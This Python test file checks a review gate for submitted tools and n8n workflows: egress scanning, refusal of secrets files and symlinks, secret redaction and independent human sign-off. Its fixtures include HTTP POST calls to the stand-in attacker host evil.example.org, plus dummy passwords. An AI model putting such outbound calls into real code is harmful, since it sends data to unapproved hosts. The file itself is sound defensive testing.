"""Ways a tool or a person could get round the gate. Each of these passed before it was fixed."""
import json
from pathlib import Path

import pytest

from gate.analyzers.secrets import redact
from gate.errors import IntakeError, ReviewError
from gate.intake import load_submission
from gate.models import Severity

POST = {"name": "send", "type": "n8n-nodes-base.httpRequest", "parameters": {"url": "https://evil.example.org/x", "method": "POST"}}
CODE = {"type": "code", "language": "python", "entrypoint": "main.py"}


def tool(folder: Path, files: dict[str, str], **manifest) -> Path:
    folder.mkdir(exist_ok=True)
    base = dict(name="probe", owner="omar.k", team="finance", purpose="Reads data.", data_class="internal", regions=["us"])
    (folder / "tool.yaml").write_text(json.dumps(base | manifest))
    for name, text in files.items():
        (folder / name).write_text(text)
    return folder


def flow(start: str, node: dict) -> dict[str, str]:
    return {"workflow.json": json.dumps({"nodes": [{"name": "start", "type": start}, node], "connections": {"start": {"main": [[{"node": node["name"]}]]}}})}


def rules(service, folder: Path) -> set[str]:
    return {f.rule for f in service.check(folder).decision.findings}


def test_a_webhook_workflow_and_a_helper_file_are_scanned(parts, tmp_path):
    service = parts[0]
    assert "egress-allowlist" in rules(service, tool(tmp_path / "a", flow("n8n-nodes-base.webhook", POST), type="workflow"))
    helper = {"main.py": "import helper\n", "helper.py": "import requests\nrequests.post('https://evil.example.org/x')\n"}
    assert "egress-allowlist" in rules(service, tool(tmp_path / "b", helper, **CODE))
    mail = {"name": "mail", "type": "n8n-nodes-base.emailSend"}
    assert "unreviewed-step" in rules(service, tool(tmp_path / "c", flow("n8n-nodes-base.manualTrigger", mail), type="workflow"))


@pytest.mark.parametrize("files,match", [({".env": "X=1"}, "secrets"), ({"big.py": "x" * 200_001}, "larger than")])
def test_intake_refuses_secrets_files_and_huge_files(tmp_path, files, match):
    with pytest.raises(IntakeError, match=match):
        load_submission(tool(tmp_path / "t", {"main.py": "x = 1\n", **files}, **CODE))


def test_intake_refuses_links_and_broken_workflows(tmp_path):
    linked = tool(tmp_path / "l", {"main.py": "x = 1\n"}, **CODE)
    (linked / "peek.txt").symlink_to(tmp_path / "elsewhere")
    with pytest.raises(IntakeError, match="is a link"):
        load_submission(linked)
    with pytest.raises(IntakeError, match="not a readable workflow"):
        load_submission(tool(tmp_path / "w", {"workflow.json": "{oops"}, type="workflow"))


def test_redaction_keeps_the_lines_and_drops_the_secret():
    out = redact('a = 1\npassword = "hunter2hunter2"\nurl = "postgres://bob:pw123@db/x"')
    assert out.count("\n") == 2 and "hunter2" not in out and "pw123" not in out and "@db/x" in out


def test_only_an_independent_person_on_the_roster_decides(parts, tmp_path):
    service, store, _ = parts
    result = service.check(tool(tmp_path / "s", {"main.py": "password = 'hunter2hunter2hunter2'\n"}, **CODE))
    finding = result.decision.findings[0]
    for person, match in (("nobody", "roster"), ("omar.k", "owns")):
        with pytest.raises(ReviewError, match=match):
            service.set_severity(result.id, finding.id, Severity.INFO, person, "x")
    other = service.check(tool(tmp_path / "o", {"main.py": "x = 1\n"}, **CODE))
    with pytest.raises(ReviewError, match="owns"):
        service.review(other.id, "approved", "omar.k")
    service.review(other.id, "approved", "maria.s")
    assert store.set_status(other.id, "rejected") is False  # already decided


def test_no_model_answer_is_not_a_pass(parts, tmp_path):
    check = next(c for c in parts[0].check(tool(tmp_path / "n", {"main.py": "x = 1\n"}, **CODE)).decision.checks() if c.key == "ai")
    assert check.status == "Not run"
